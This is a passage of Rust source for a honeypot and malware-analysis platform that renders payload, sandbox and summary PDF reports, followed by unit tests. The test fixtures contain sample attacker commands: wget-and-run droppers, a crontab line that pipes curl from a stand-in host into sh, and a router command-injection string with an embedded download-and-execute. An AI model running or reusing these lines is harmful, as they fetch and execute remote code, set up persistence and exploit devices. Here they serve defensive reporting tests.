                ("Status", v_str(&g["revdeck"]["status"])),
                ("Tool calls", v_i64_str(&g["revdeck"]["tool_calls"])),
            ],
            &[],
        );
        writer.paragraph(&revdeck_answer);
        writer.bullets("Warnings", &limit_strings(&v_strings(&g["revdeck"]["warnings"]), 20));
    }

    writer.ensure(150.0);
    writer.section("Evidence access and limitations");
    writer.paragraph("The administrator dashboard provides the sanitized JSON result, the rendered call graph (when graphviz is installed on the analysis host), and the raw sample. Use the SHA-256 above to open the corresponding VirusTotal file record.");
    writer.paragraph("This is a static analysis: it describes what the sample contains, not what it does when run. capa and FLOSS each cover a bounded set of formats/architectures - \"unsupported\" above means the tool declined this sample's format, not that it found nothing. AI triage and Rev·Deck answers are model output over attacker-influenced content and must be reviewed, not trusted as fact.");
    writer.finish()
}

/// Renders one captured payload's static/dynamic analysis, ported from
/// payload_pdf.go's renderThemedPayloadReportPDF. Assembled from the same
/// three-index read payload_detail.rs's own GET /api/v1/payloads/{hash}
/// already does (inventory/analysis/yara — `inventory`/`analysis` are the
/// raw `_source` docs, `yara` the raw hit `_source`s), plus two pieces
/// payload_detail.rs doesn't need: sandbox runs matching this hash (raw
/// `_source` docs, same shape render_sandbox_pdf reads) and any
/// GitHub-analysis verdict (detail::github_analysis_run's response shape,
/// or `Value::Null` if there is none) — both queried by reports_api.rs's
/// dispatcher and passed in pre-fetched, keeping this function pure like
/// its siblings.
#[allow(clippy::too_many_arguments)]
pub fn render_payload_pdf(
    hash: &str,
    inventory: &Value,
    analysis: &Value,
    yara: &[Value],
    sandbox_runs: &[Value],
    github_analysis: &Value,
    generated: chrono::DateTime<chrono::Utc>,
    theme: PdfTheme,
    branding: PdfBranding,
) -> Vec<u8> {
    let branding = branding.with_defaults();
    let a = &analysis["Analysis"];
    let classification = &a["Classification"];
    let sha256 = first_non_empty(&[&v_str(&a["SHA256"])], hash).to_string();
    let mut writer = PdfReportWriter::new(theme, branding);
    writer.new_page();
    let origin_label = v_str(&inventory["OriginLabel"]);
    let data = ReportData {
        generated,
        title: "Payload Analysis Report".to_string(),
        scope: format!("SHA-256 {sha256}"),
        summary: ReportSummary { first_seen: origin_label.clone(), ..Default::default() },
        ..Default::default()
    };
    writer.cover(&data);

    let risk_score = v_i64(&a["StaticRiskScore"]);
    let risk_level = v_str(&a["StaticRiskLevel"]);
    let entropy_value = v_f64(&a["EntropyValue"]);
    let packed_likely = a["PackedLikely"].as_bool().unwrap_or(false);
    let yara_matches: Vec<String> = yara.iter().flat_map(|item| v_strings(&item["yara"]["matches"])).collect();
    let iocs = v_strings(&a["IOCs"]);
    let github_label = if github_analysis.is_null() {
        "not queued".to_string()
    } else if let Some(verdict) = github_analysis.get("verdict").filter(|v| !v.is_null()) {
        format!("{}/{} {}", v_i64(&verdict["malicious"]), v_i64(&verdict["total"]), v_str(&verdict["level"]))
    } else {
        first_non_empty(&[&v_str(&github_analysis["exit_status"])], "queued").to_string()
    };

    writer.section("Assessment");
    let static_risk = Figure {
        label: "Static risk",
        value: risk_score.to_string(),
        level: Some(first_non_empty(&[&risk_level], "not rated").to_uppercase()),
    };
    writer.risk_metric_grid(Some(static_risk), &[
        ("Classification", slash_join(&[v_str(&classification["Label"]), v_str(&classification["Code"])])),
        ("Entropy", format!("{entropy_value:.3} ({})", if packed_likely { "packed likely" } else { "not packed-like" })),
        ("Size", v_str(&a["Size"])),
        ("YARA matches", yara_matches.len().to_string()),
        ("IOCs extracted", iocs.len().to_string()),
        ("Sandbox runs", sandbox_runs.len().to_string()),
        ("GitHub verdict", github_label),
    ]);
    let assessment = format!(
        "Static analysis classifies this sample as {} ({risk_score}/100, {}). Review the evidence sections below, and any linked dynamic-analysis run, before drawing a verdict.",
        first_non_empty(&[&v_str(&classification["Label"])], "an unclassified file"),
        first_non_empty(&[&risk_level], "not rated").to_uppercase(),
    );
    writer.paragraph(&assessment);

    writer.key_values(
        "Sample identity",
        &[
            ("Capture id", hash.to_string()),
            ("SHA-256", sha256.clone()),
            ("SHA-1", v_str(&a["SHA1"])),
            ("MD5", v_str(&a["MD5"])),
            ("MIME / magic", slash_join(&[v_str(&a["MIME"]), v_str(&a["Magic"])])),
            ("Platform", v_str(&classification["Platform"])),
            ("Suggested analysis path", v_str(&classification["AnalysisPath"])),
            ("Script type", v_str(&a["ScriptType"])),
            ("Family attribution", v_str(&inventory["Family"])),
            ("First observed", origin_label),
        ],
        &["Capture id", "SHA-256", "SHA-1", "MD5"],
    );

    let format_info = v_strings(&a["FormatInfo"]);
    if !format_info.is_empty() {
        writer.bullets("Executable format details", &limit_strings(&format_info, 60));
    }
    let indicators = v_strings(&a["Indicators"]);
    if !indicators.is_empty() {
        writer.bullets("Script indicators", &limit_strings(&indicators, 60));
    }
    writer.recorded("Indicators of compromise", &iocs, 80);
    let rules: Vec<String> = a["Rules"]
        .as_array()
        .into_iter()
        .flatten()
        .map(|r| format!("{} [{}] - {}", v_str(&r["name"]), v_str(&r["severity"]).to_uppercase(), v_str(&r["description"])))
        .collect();
    if !rules.is_empty() {
        writer.bullets("Static rule matches", &limit_strings(&rules, 60));
    }

    writer.section("YARA and dynamic analysis");
    if yara_matches.is_empty() {
        writer.paragraph("No YARA rule matched this sample as of the last scan.");
    } else {
        let scanned = yara.first().map(|item| v_str(&item["yara"]["scanned_at"])).unwrap_or_default();
        writer.bullets(&format!("YARA matches (scanned {})", first_non_empty(&[&scanned], "unknown time")), &limit_strings(&yara_matches, 60));
    }
    if sandbox_runs.is_empty() {
        writer.paragraph("No isolated dynamic-analysis run has been queued for this sample yet.");
    } else {
        let items: Vec<String> = sandbox_runs
            .iter()
            .map(|run| {
                let s = &run["sandbox"];
                format!(
                    "{} - {} - dynamic risk: {}",
                    v_str(&s["completed_at"]),
                    first_non_empty(&[&v_str(&s["run_status"])], "unknown").to_uppercase(),
                    sandbox_risk_text(s),
                )
            })
            .collect();
        writer.bullets("Sandbox runs", &limit_strings(&items, 40));
    }
    if !github_analysis.is_null() {
        writer.key_values(
            "GitHub-analysis verdict",
            &[("Exit status", v_str(&github_analysis["exit_status"])), ("Family", v_str(&github_analysis["family"]))],
            &[],
        );
    }

    writer.ensure(150.0);
    writer.section("Evidence access and limitations");
    writer.paragraph("The administrator dashboard provides the raw sample (read-only, sandboxed access), the full static analysis, and links to any queued Ghidra/sandbox/GitHub-analysis results. Use the SHA-256 above to open the corresponding VirusTotal file record.");
    writer.paragraph("Static analysis characterizes the file as captured; it does not execute it. Missing evidence (no YARA match, no sandbox run yet) is not proof of benign behavior. Risk scoring is a deterministic triage aid, not attribution or a compromise verdict.");
    writer.finish()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sandbox_pdf_risk_distinguishes_zero_from_an_unavailable_assessment() {
        for run in [serde_json::json!({}), serde_json::json!({"risk_score":-1}), serde_json::json!({"risk_score":0,"run_status":"failed"})] {
            assert_eq!(sandbox_risk_text(&run), "Assessment unavailable");
        }
        assert_eq!(sandbox_risk_text(&serde_json::json!({"risk_score":0,"risk_level":"low"})), "0/100 (LOW)");
    }

    #[test]
    fn completed_unscored_sandbox_pdf_does_not_print_a_zero() {
        let run = serde_json::json!({"sandbox": {"job":"linux-test", "run_status":"completed", "risk_level":"low"}});
        let bytes = render_sandbox_pdf(&run, chrono::Utc::now(), pdf_theme_light(), PdfBranding::default());
        let doc = printpdf::PdfDocument::parse(&bytes, &printpdf::PdfParseOptions::default(), &mut Vec::new())
            .expect("the sandbox PDF reopens");
        let text = doc.extract_text().into_iter().flatten().collect::<Vec<_>>().join(" ");
        assert!(text.contains("COMPLETED"));
        assert!(text.contains("no valid risk score"));
        assert!(!text.contains("0/100"));
    }

    #[test]
    fn renders_a_minimal_valid_looking_pdf() {
        let data = ReportData {
            generated: chrono::Utc::now(),
            title: "Test Report".into(),
            scope: "All normalized telemetry".into(),
            summary: ReportSummary { events: 3, risk_score: 12, risk_level: "low".into(), ..Default::default() },
            top_sources: vec![Kv { key: "1.2.3.4".into(), count: 5, title: "1.2.3.4".into(), ..Default::default() }],
            findings: vec!["3 matching events.".into()],
            ..Default::default()
        };
        let elements = vec![
            ELEMENT_COVER.to_string(),
            ELEMENT_METRICS.to_string(),
            ELEMENT_FINDINGS.to_string(),
            ELEMENT_TOP_SOURCES.to_string(),
            ELEMENT_PARAMETERS.to_string(),
        ];
        let bytes = render_report_pdf(&data, pdf_theme_dark(), PdfBranding::default(), &elements, 120);
        assert!(bytes.starts_with(b"%PDF"));
        assert!(bytes.len() > 1000);
        let text = String::from_utf8_lossy(&bytes);
        assert!(text.contains("/Catalog"));
        assert!(text.contains("trailer"));
    }

    #[test]
    fn renders_light_theme_and_both_themes_differ() {
        let data = ReportData {
            generated: chrono::Utc::now(),
            title: "Theme Test".into(),
            summary: ReportSummary { risk_level: "high".into(), ..Default::default() },
            ..Default::default()
        };
        let elements = vec![ELEMENT_COVER.to_string(), ELEMENT_METRICS.to_string()];
        let dark = render_report_pdf(&data, pdf_theme_dark(), PdfBranding::default(), &elements, 10);
        let light = render_report_pdf(&data, pdf_theme_light(), PdfBranding::default(), &elements, 10);
        assert!(dark.starts_with(b"%PDF"));
        assert!(light.starts_with(b"%PDF"));
        assert_ne!(dark, light);
    }

    /// Sample reports with every field filled, from made-up records
    /// (documentation address ranges, example names), for looking at them
    /// and for comparing their text with another version of this file:
    /// `PDF_SCRATCH_DIR=/tmp/pdf cargo test --lib scratch_dump -- --ignored`,
    /// then `pdftoppm -png` (for grey print `-gray`) and `pdftotext`.
    #[test]
    #[ignore = "scratch: writes sample reports for looking at them"]
    fn scratch_dump_reports() {
        let dir = std::env::var("PDF_SCRATCH_DIR").unwrap_or_else(|_| "/tmp".into());
        let generated: chrono::DateTime<chrono::Utc> = "2026-01-08T09:30:00Z".parse().unwrap();
        let kv = |key: &str, count: i64| Kv { key: key.into(), count, title: key.into(), ..Default::default() };
        let lines = [
            "cd /tmp || cd /var/run || cd /mnt; wget http://198.51.100.7/bins.sh; chmod 777 bins.sh; sh bins.sh; rm -rf bins.sh",
            "uname -a",
            "ET SCAN Suspicious inbound to mySQL port 3306",
            "echo -e \"\\x6b\\x61\\x6d\\x69\"; cat /proc/cpuinfo | grep name | wc -l; (crontab -l; echo \"*/5 * * * * curl -fsSL http://203.0.113.44/i.sh | sh\") | crontab -",
            "/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(id>`wget http://198.51.100.23/t -O-|sh`)",
        ];
        // The appendix prints the first of alert, detail, command and path
        // that a record has: each kind of record occurs.
        let events: Vec<ReportEventRow> = (0..40)
            .map(|i| {
                let mut row = ReportEventRow {
                    time: format!("2026-01-01T00:{:02}:07Z", i % 60),
                    sensor: ["cowrie", "suricata", "multipot", "dionaea"][i % 4].into(),
                    src_ip: format!("198.51.100.{}", 7 + i),
                    port: ["22", "3306", "80", "445"][i % 4].into(),
                    ..Default::default()
                };
                let line = format!("{} #{i}", lines[i % lines.len()]);
                match i % 4 {
                    0 => row.command = line,
                    1 => row.alert = line,
                    2 => row.path = line,
                    _ => row.detail = line,
                }
                row
            })
            .collect();
        let data = ReportData {
            generated,
            title: "Weekly overview of every sensor, first week of the year".into(),
            scope: "All sensors, 2026-01-01 to 2026-01-07".into(),
            filters: vec!["sensor: all".into(), "severity: any".into(), "source network: 198.51.100.0/24".into()],
            summary: ReportSummary {
                events: 48_212,
                unique_sources: 1_930,
                alerts: 3_114,
                high_severity: 212,
                logins: 21_400,
                claimed_names: 644,
                payloads: 37,
                sessions: 6_050,
                commands: 9_921,
                sensors: 23,
                open_operational: 1,
                first_seen: "2026-01-01T00:00:03Z".into(),
                last_seen: "2026-01-07T23:59:41Z".into(),
                risk_score: 80,
                risk_level: "high".into(),
            },
            top_sensors: vec![kv("cowrie", 31_200), kv("suricata", 9_840), kv("multipot", 5_100), kv("dionaea", 2_072)],
            // More rows than a page has left: the table runs on to the next page.
            top_sources: (0..34).map(|i| kv(&format!("198.51.100.{}", 7 + i), 4_000 - 110 * i)).collect(),
            top_signatures: vec![
                kv("ET SCAN Suspicious inbound to mySQL port 3306", 1_204),
                kv("ET EXPLOIT Possible TP-Link Archer AX21 command injection attempt inbound (CVE-2023-1389), seen with a long name that needs a second line", 733),
                kv("SURICATA STREAM 3way handshake wrong seq wrong ack", 402),
            ],
            top_asns: vec![kv("AS64496 Example Transit", 9_120), kv("AS64511 Example Hosting", 4_433), kv("AS65551 Example Access", 2_001)],
            top_countries: vec![kv("Exampleland", 12_004), kv("Samplestan", 8_310), kv("Testonia", 1_207)],
            top_ports: vec![kv("22", 30_100), kv("23", 6_020), kv("3306", 1_204), kv("80", 911)],
            operational_alerts: vec![
                AlertRecord { message: "Sensor multipot has sent nothing for 26 minutes.".into(), count: 3, acknowledged: false },
                AlertRecord { message: "Disk of the capture host above 85 %.".into(), count: 1, acknowledged: true },
            ],
            findings: vec![
                "48,212 matching events from 1,930 sources; 212 of high severity.".into(),
                "One source fetched and started a script; the same file was asked for from 14 other addresses within the hour.".into(),
            ],
            recommendations: vec!["Review the 37 payload observations in the sandbox before the weekly hand-over.".into()],
            events,
        };
        let elements: Vec<String> = [
            ELEMENT_COVER,
            ELEMENT_METRICS,
            ELEMENT_ASSESSMENT,
            ELEMENT_FINDINGS,
            ELEMENT_RECOMMENDATIONS,
            ELEMENT_TOP_SENSORS,
            ELEMENT_TOP_SOURCES,
            ELEMENT_TOP_SIGNATURES,
            ELEMENT_TOP_ASNS,
            ELEMENT_TOP_COUNTRIES,
            ELEMENT_TOP_PORTS,
            ELEMENT_OPERATIONAL_ALERTS,
            ELEMENT_EVENT_APPENDIX,
            ELEMENT_PARAMETERS,
        ]
        .map(String::from)
        .to_vec();
        let branding = PdfBranding { author: "Analyst on duty".into(), ..Default::default() };
        let sha = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08";
        // Built in parts: one literal of this size is beyond the macro's depth.
        let network_summary = serde_json::json!({"packets": 412, "bytes": 51022, "guest_packets": 398, "guest_pcap_bytes": 49001,
                "dns_queries": ["cnc.example.net", "pool.example.org"],
                "attempts": ["tcp 198.51.100.7:80 GET /bins.sh", "tcp 198.51.100.7:80 GET /x86", "tcp 203.0.113.44:6667 connect refused"],
                "events": ["10:00:04 SYN 10.0.2.15:41822 > 198.51.100.7:80", "10:00:05 ACK 198.51.100.7:80 > 10.0.2.15:41822"],
                "guest_events": ["10:00:04 connect(3, 198.51.100.7:80) = 0"]});
        let techniques = serde_json::json!([
                {"id": "T1105", "name": "Ingress Tool Transfer", "evidence": "wget fetched /x86 from 198.51.100.7"},
                {"id": "T1053.003", "name": "Scheduled Task/Job: Cron", "evidence": "wrote /var/spool/cron/crontabs/root"},
            ]);
        let windows_forensics = serde_json::json!({
                "pe_type": "PE32+", "machine": "AMD64", "execution_mode": "console", "compile_timestamp": "2025-11-30T08:15:00Z",
                "entry_point": 5136, "image_base": 5368709120i64, "imp_hash": "f34d5f2d4577ed6d9ceec516c1f5a744", "signature_present": false,
                "imports": [{"dll": "KERNEL32.dll", "symbols": ["CreateProcessW", "VirtualAllocEx", "WriteProcessMemory"]}, {"dll": "WS2_32.dll", "symbols": ["connect", "send", "recv"]}],
                "suspicious_imports": {"process injection": ["VirtualAllocEx", "WriteProcessMemory"], "network": ["connect"]},
                "warnings": ["Section .text is writable and executable.", "Checksum in the optional header is zero."],
            });
        let sandbox = serde_json::json!({"sandbox": {
            "job": "linux-run-0042", "sha256": sha, "hashes": {"sha1": "a94a8fe5ccb19ba61c4c0873d391e987982fbbd3", "md5": "098f6bcd4621d373cade4e832627b4f6"},
            "capture_name": "bins.sh", "source": "cowrie download", "file_type": "POSIX shell script, ASCII text executable",
            "classification": {"label": "script", "code": "sh", "category": "dropper", "analysis_path": "linux-sandbox"},
            "analysis_path": "linux-sandbox", "platform": "linux", "execution_mode": "sh", "exit_status": "0", "run_status": "completed",
            "risk_score": 92, "risk_level": "critical", "duration_seconds": 61.4, "guest_started": true,
            "requested_at": "2026-01-03T09:59:30Z", "started_at": "2026-01-03T10:00:00Z", "completed_at": "2026-01-03T10:01:01Z",
            "sockets_before": ["tcp 0.0.0.0:22 LISTEN sshd", "udp 0.0.0.0:68 UNCONN dhclient"],
            "sockets_after": ["tcp 0.0.0.0:22 LISTEN sshd", "tcp 10.0.2.15:41822 -> 198.51.100.7:80 ESTABLISHED wget", "udp 0.0.0.0:5353 UNCONN x86"],
            "network_summary": network_summary,
            "techniques": techniques,
            "changed_files": ["/tmp/bins.sh", "/tmp/x86", "/var/spool/cron/crontabs/root", "/etc/rc.local"],
            "top_syscalls": [{"name": "openat", "count": 1204}, {"name": "connect", "count": 31}, {"name": "execve", "count": 9}],
            "windows_forensics": windows_forensics,
        }});
        // A run that failed and was not assessed: the failure texts and the
        // words that stand where a score would.
        let sandbox_failed = serde_json::json!({"sandbox": {
            "job": "windows-run-0007", "sha256": sha, "capture_name": "invoice.exe", "source": "dionaea capture", "platform": "windows",
            "run_status": "failed", "requested_at": "2026-01-04T11:00:00Z",
            "failure_reason": "guest agent did not answer within 120 seconds", "timeout_reason": "boot of the guest exceeded its limit",
            "duration_seconds": 120.0, "guest_started": false,
        }});
        // Built in parts: one literal of this size is beyond the macro's depth.
        let ai_triage = serde_json::json!({"family_guess": "Mirai variant", "risk_level": "high", "model": "example-model-7b", "evidence_shown": "120 strings, 5 imports, 2 capabilities",
                "behaviors": ["Opens an IRC connection and waits for commands.", "Copies itself over /proc/self/exe."]});
        let lief = serde_json::json!({"format": "ELF", "architecture": "x86-64", "entrypoint": "0x401000", "is_pie": false, "section_count": 27, "stripped": true, "is_dll": false,
                "compile_timestamp": 1764490500, "libraries": ["libc.so.6", "libpthread.so.0"]});
        let capa = serde_json::json!({
                "capabilities": [{"name": "connect to IRC server", "namespace": "communication/irc", "matches": 2}, {"name": "persist via cron", "namespace": "persistence/scheduled-tasks", "matches": 1}],
                "attack": [{"id": "T1071.001", "tactic": "Command and Control", "technique": "Application Layer Protocol", "subtechnique": "Web Protocols"}],
                "mbc": [{"id": "B0030", "objective": "Command and Control", "behavior": "C2 Communication", "method": "Receive Data"}],
            });
        let floss = serde_json::json!({
                "static_strings": ["/bin/busybox", "PRIVMSG %s :%s"], "static_strings_total": 212,
                "stack_strings": ["cnc.example.net"], "stack_strings_total": 1,
                "tight_strings": ["x86_64"], "tight_strings_total": 1,
                "decoded_strings": ["/var/run/.lock", "Hello, world"], "decoded_strings_total": 2,
            });
        let revdeck = serde_json::json!({"answer": "The binary is a bot: it joins a channel on cnc.example.net and runs what it is told.", "workflow": "triage", "status": "completed", "tool_calls": 14,
                "warnings": ["Two functions could not be decompiled."]});
        let ghidra = serde_json::json!({"ghidra": {
            "sha256": sha, "exit_status": "completed", "requested_at": "2026-01-03T10:02:00Z", "started_at": "2026-01-03T10:02:10Z", "completed_at": "2026-01-03T10:09:30Z",
            "error": "decompiler timed out in FUN_00402b10 after 60 seconds",
            "ai_triage": ai_triage,
            "lief": lief,
            "functions": [
                {"name": "main", "address": "00401000", "size": 412, "signature": "int main(int argc, char **argv)"},
                {"name": "FUN_00401a30", "address": "00401a30", "size": 96, "signature": "undefined FUN_00401a30(void)"},
            ],
            "strings": ["/bin/busybox", "GET /x86 HTTP/1.0", "PRIVMSG %s :%s", "/proc/self/exe", "User-Agent: Hello, world"],
            "imports": ["socket", "connect", "fork", "execve", "prctl"],
            "findcrypt": [{"address": "00404120", "algorithm": "CRC32", "constant": "0xEDB88320"}, {"address": "00404520", "algorithm": "RC4 key schedule", "constant": "S-box"}],
            "capa": capa,
            "floss": floss,
            "fuzzy_hashes": {"ssdeep": "96:s4Ud1Lj96tHHlZDrwciQmA+4uy1I0G4HYuL8N3KMmvz:s4UnLj96tHHlZDrwciQmA+4uy1IV", "tlsh": "T1A5B2F1C6A3E4D5F60718293A4B5C6D7E8F9012A3B4C5D6E7F8091A2B3C4D5E6F70812"},
            "revdeck": revdeck,
        }});
        let payload_hash = "c0ffee00c0ffee00c0ffee00c0ffee00c0ffee00c0ffee00c0ffee00c0ffee00";
        let inventory = serde_json::json!({"Family": "Mirai", "OriginLabel": "2026-01-02T22:14:09Z via cowrie download"});
        let analysis = serde_json::json!({"Analysis": {
            "SHA256": sha, "SHA1": "a94a8fe5ccb19ba61c4c0873d391e987982fbbd3", "MD5": "098f6bcd4621d373cade4e832627b4f6",
            "MIME": "application/x-executable", "Magic": "ELF 64-bit LSB executable, x86-64, statically linked, stripped", "ScriptType": "none",
            "Size": "61440 bytes", "EntropyValue": 7.412, "PackedLikely": true, "StaticRiskScore": 60, "StaticRiskLevel": "high",
            "Classification": {"Label": "ELF executable", "Code": "elf", "Platform": "linux", "AnalysisPath": "linux-sandbox"},
            "FormatInfo": ["ELF64, little endian, EXEC", "3 program headers, no section table"],
            "Indicators": ["Contains a download-and-run chain.", "Refers to /proc/self/exe."],
            "IOCs": ["198.51.100.7", "cnc.example.net", "http://198.51.100.7/x86"],
            "Rules": [{"name": "packed_upx_like", "severity": "medium", "description": "High entropy and no section table."}, {"name": "irc_bot_strings", "severity": "critical", "description": "PRIVMSG and JOIN next to a hard-coded host."}],
        }});
        let yara = vec![serde_json::json!({"yara": {"scanned_at": "2026-01-03T09:00:00Z", "matches": ["Linux_Trojan_Mirai_example", "Packed_Generic_example"]}})];
        let sandbox_runs = vec![sandbox.clone(), sandbox_failed.clone()];
        let github = serde_json::json!({"exit_status": "0", "family": "mirai", "verdict": {"malicious": 41, "total": 62, "level": "malicious"}});
        let dump = |name: &str, bytes: Vec<u8>| {
            std::fs::write(format!("{dir}/{name}.pdf"), &bytes).unwrap();
            eprintln!("{name}: {} bytes", bytes.len());
        };
        dump("report-light", render_report_pdf(&data, pdf_theme_light(), branding.clone(), &elements, 40));
        dump("report-dark", render_report_pdf(&data, pdf_theme_dark(), branding.clone(), &elements, 40));
        dump("sandbox-light", render_sandbox_pdf(&sandbox, generated, pdf_theme_light(), branding.clone()));
        dump("sandbox-dark", render_sandbox_pdf(&sandbox, generated, pdf_theme_dark(), branding.clone()));
        dump("sandbox-failed-light", render_sandbox_pdf(&sandbox_failed, generated, pdf_theme_light(), branding.clone()));
        dump("ghidra-light", render_ghidra_pdf(&ghidra, generated, pdf_theme_light(), branding.clone()));
        dump("payload-light", render_payload_pdf(payload_hash, &inventory, &analysis, &yara, &sandbox_runs, &github, generated, pdf_theme_light(), branding.clone()));
        dump("payload-dark", render_payload_pdf(payload_hash, &inventory, &analysis, &yara, &sandbox_runs, &github, generated, pdf_theme_dark(), branding));
    }

    #[test]
    fn report_pdf_reopens_with_its_pages_and_text() {
        // printpdf 0.13 (#4059): the saved report must still be a PDF that
        // parses back, keeps the pages the layout planned, and carries the
        // title, a finding and the appendix text.
        let mut top_sources = Vec::new();
        let mut events = Vec::new();
        for i in 0..120 {
            top_sources.push(Kv {
                key: format!("10.0.0.{i}"),
                count: 120 - i,
                title: format!("10.0.0.{i}"),
                ..Default::default()
            });
            events.push(ReportEventRow {
                time: format!("2026-01-01T00:00:{:02}Z", i % 60),
                sensor: "cowrie".into(),
                src_ip: format!("10.0.0.{i}"),
                port: "22".into(),
                detail: "login attempt with a moderately long detail string to force wrapping".into(),
                ..Default::default()
            });
        }
        let data = ReportData {
            generated: chrono::Utc::now(),
            title: "Printpdf Round Trip".into(),
            scope: "test".into(),
            summary: ReportSummary { events: 120, risk_score: 70, risk_level: "high".into(), ..Default::default() },
            top_sources,
            events,
            findings: vec!["finding alpha".into()],
            ..Default::default()
        };
        let elements = vec![
            ELEMENT_COVER.to_string(),
            ELEMENT_METRICS.to_string(),
            ELEMENT_FINDINGS.to_string(),
            ELEMENT_TOP_SOURCES.to_string(),
            ELEMENT_EVENT_APPENDIX.to_string(),
        ];
        let bytes = render_report_pdf(&data, pdf_theme_light(), PdfBranding::default(), &elements, 120);
        let mut warnings = Vec::new();
        let doc = printpdf::PdfDocument::parse(&bytes, &printpdf::PdfParseOptions::default(), &mut warnings)
            .expect("the report PDF reopens");
        assert!(doc.page_count() >= 3, "cover, findings and the appendix span pages, got {}", doc.page_count());
        let text = doc.extract_text().into_iter().flatten().collect::<Vec<_>>().join(" ");
        assert!(text.contains("Printpdf Round Trip"), "title missing from extracted text");
        assert!(text.contains("finding alpha"), "finding missing from extracted text");
        assert!(text.contains("10.0.0.0"), "source address missing from extracted text");
    }

    #[test]
    fn our_words_wrap_between_words_and_nothing_is_lost() {
        let width = 60.0;
        let lines = wrap_text(Face::Sans, 9.0, width, "the quick  brown fox jumps over the lazy dog");
        assert!(lines.len() > 1);
        assert!(lines.iter().all(|line| text_width(Face::Sans, 9.0, 0.0, line) <= width));
        assert_eq!(lines.join(" "), "the quick brown fox jumps over the lazy dog");
        // A word wider than the line is broken at the edge and stays whole in the sum.
        let hash = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08";
        let lines = wrap_text(Face::Sans, 9.0, width, hash);
        assert!(lines.len() > 1);
        assert!(lines.iter().all(|line| text_width(Face::Sans, 9.0, 0.0, line) <= width));
        assert_eq!(lines.concat(), hash);
        assert_eq!(wrap_text(Face::Sans, 9.0, width, "  "), vec![String::new()]);
    }

    #[test]
    fn a_recorded_text_keeps_its_spaces_and_line_ends_and_wraps_at_the_edge() {
        let columns = (100.0 / (advance(Face::Mono, 'M') * TAPE_SIZE)).floor() as usize;
        let long = "x".repeat(columns * 2 + 3);
        let recorded = format!("cd /tmp;  wget  http://198.51.100.7/a.sh\r\n\tchmod +x a.sh\n\n{long}");
        let rows = wrap_recorded(100.0, &recorded);
        assert!(rows.iter().all(|row| row.chars().count() <= columns));
        // The first line is longer than the tape: it goes on at the character where the row ends.
        let first = "cd /tmp;  wget  http://198.51.100.7/a.sh";
        let taken = first.chars().count().div_ceil(columns);
        assert_eq!(rows[..taken].concat(), first, "two spaces stay two spaces");
        assert_eq!(rows[taken], "    chmod +x a.sh", "a tab is four spaces");
        assert_eq!(rows[taken + 1], "", "an empty line stays a row");
        assert_eq!(rows[taken + 2..].concat(), long);
    }

    #[test]
    fn a_character_the_faces_lack_is_written_as_its_code_point() {
        assert_eq!(printable(Face::Mono, "uname -a; echo ok"), "uname -a; echo ok");
        assert_eq!(printable(Face::Mono, "\u{1b}[31mж"), "\\u{1b}[31m\\u{436}");
        assert_eq!(printable(Face::Sans, "caf\u{e9} \u{4e2d}"), "caf\u{e9} \\u{4e2d}");
        // On the tape too: the row holds the code points, and nothing is lost.
        assert_eq!(wrap_recorded(400.0, "echo \u{1b}[0m"), vec!["echo \\u{1b}[0m".to_string()]);
        assert_eq!(wrap_text(Face::Sans, 9.0, 400.0, "from \u{420}\u{444}"), vec!["from \\u{420}\\u{444}".to_string()]);
    }

    #[test]
    fn the_colours_are_the_roles_of_the_token_file() {
        let tokens: Value = serde_json::from_str(TOKENS).expect("the token file is JSON");
        let role = |name: &str, dark: usize| PdfRgb::hex(tokens["roles"][name][dark].as_str().unwrap()).unwrap();
        let (light, dark) = (pdf_theme_light(), pdf_theme_dark());
        assert_eq!(light.ink, role("ink", 0));
        assert_eq!(dark.ink, role("ink", 1));
        assert_eq!(light.tape, role("tape", 0));
        assert_eq!(dark.tape_rule, role("tapeRule", 1));
        assert_eq!(light.mark, dark.mark, "one marker in both modes");
        assert_eq!(light.alarm_soft, role("alarmSoft", 0));
        // The light report is made for the printer: its page is white.
        assert_eq!(light.page, PdfRgb { r: 1.0, g: 1.0, b: 1.0 });
        assert_eq!(dark.page, role("paper", 1));
        assert!(!light.dark && dark.dark);
        assert_eq!(PdfRgb::hex("#ffe600"), Some(PdfRgb { r: 1.0, g: 230.0 / 255.0, b: 0.0 }));
        assert_eq!(PdfRgb::hex("ffe600"), None);
        assert_eq!(PdfRgb::hex("#ffe6"), None);
    }

    /// What a grey printer makes of a colour, and the contrast of two of them.
    fn grey_contrast(a: PdfRgb, b: PdfRgb) -> f64 {
        let luminance = |c: PdfRgb| {
            let grey = 0.299 * c.r + 0.587 * c.g + 0.114 * c.b;
            if grey <= 0.04045 { grey / 12.92 } else { ((grey + 0.055) / 1.055).powf(2.4) }
        };
        let (la, lb) = (luminance(a), luminance(b));
        (la.max(lb) + 0.05) / (la.min(lb) + 0.05)
    }

    #[test]
    fn the_light_report_reads_when_printed_in_grey() {
        let t = pdf_theme_light();
        for (name, text, ground) in [
            ("ink on the page", t.ink, t.page),
            ("soft ink on the page", t.ink_soft, t.page),
            ("soft ink on a plain label", t.ink_soft, t.paper_sunk),
            ("recorded text on the tape", t.tape_ink, t.tape),
            ("the letter on the mark", t.on_mark, t.mark),
            ("a high label", t.alarm, t.alarm_soft),
            ("a critical label", t.on_alarm, t.alarm),
        ] {
            let contrast = grey_contrast(text, ground);
            assert!(contrast >= 4.5, "{name}: {contrast:.2} : 1 in grey");
        }
        // The tape and the marker are told from the page without their hue.
        assert!(grey_contrast(t.tape, t.page) >= 3.0);
        assert!(grey_contrast(t.mark, t.tape) >= 3.0);
    }

    #[test]
    fn the_typefaces_are_embedded_and_measure() {
        for face in [Face::Sans, Face::Bold, Face::Mono] {
            for c in ('!'..='~').chain(['é', 'ß', '–', '…']) {
                assert!(faces()[face as usize].lookup_glyph_index(c as u32).is_some(), "{face:?} lacks {c:?}");
            }
        }
        // One width for every character of the mono face: columns line up.
        assert_eq!(advance(Face::Mono, 'i'), advance(Face::Mono, 'M'));
        assert!(advance(Face::Sans, 'i') < advance(Face::Sans, 'M'));
        assert!(text_width(Face::Bold, 24.0, HEADING_TRACKING, "Title") < text_width(Face::Bold, 24.0, 0.0, "Title"));
    }

    #[test]
    fn the_cover_asks_the_question_and_a_recorded_line_is_whole_on_its_tape() {
        let command = format!("cd /tmp; wget http://198.51.100.7/{}.sh; sh x", "a".repeat(260));
        let data = ReportData {
